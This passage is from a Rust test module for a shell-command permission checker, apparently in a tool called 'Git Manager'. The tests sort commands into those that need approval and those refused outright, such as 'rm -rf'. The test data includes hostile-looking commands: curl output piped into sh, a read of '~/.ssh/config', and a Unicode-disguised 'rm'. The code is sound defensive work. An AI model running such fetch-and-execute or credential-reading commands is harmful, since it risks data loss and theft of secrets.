                "echo x > y", "cat a >> b", "rm x", "A=1 ls", "$X y", "git commit -m x", "git push", "git -c alias.x=y log",
                "git diff --output=x", "git diff --ext-diff", "curl https://x.y", "find . -name x", "vitest run {test}",
                "npm test -- --reporter=dot", "PATH=. ls", "ls 'unclosed; x' && make",
                "npm run format", "npm install rimraf", "pnpm format", "git commit -m 'rm -rf is gone'", "cp a /tmp/b",
                "echo x > /tmp/y", "mv a b", "chmod -R u+x scripts", "$HOME/bin/tool -r x", "\"$(npm bin)/vitest\" run",
                "grep $(cat x) -r y > z", "curl https://x.y/api | python3 -m json.tool", "curl https://x.y/health && sh test.sh",
                "cargo publish --dry-run", "kill 12", "docker run alpine ls", "cat x | node build.js", "./configure --prefix=/tmp/x",
                "X=$(curl https://x.y/v); sh test.sh", "cat ~/.ssh/config | tee a", "cd /tmp/x && make",
            ],
            Verdict::Asks,
        );
    }

    #[test]
    fn strange_text_ends_too() {
        for text in ["", " ", "'", "\"", "\\", "$(", ")", "`", ">", "2>", "((((", "&&&&", "|", "\u{202e}rm", "👩🏽‍🚀", "#", "a\0b"] {
            judge(text);
        }
        judge(&"$(".repeat(10_000));
        judge(&"sh -c ".repeat(300));
    }

    #[test]
    fn a_refused_command_says_why() {
        assert_eq!(
            allowed(" rm -rf x "),
            Err("Git Manager does not run rm: it deletes whole folders, and they do not go to the trash. If you are sure, use a terminal.".into())
        );
        assert_eq!((allowed(" npm test "), allowed(" ")), (Ok("npm test"), Err(NO_COMMAND.into())));
    }
}
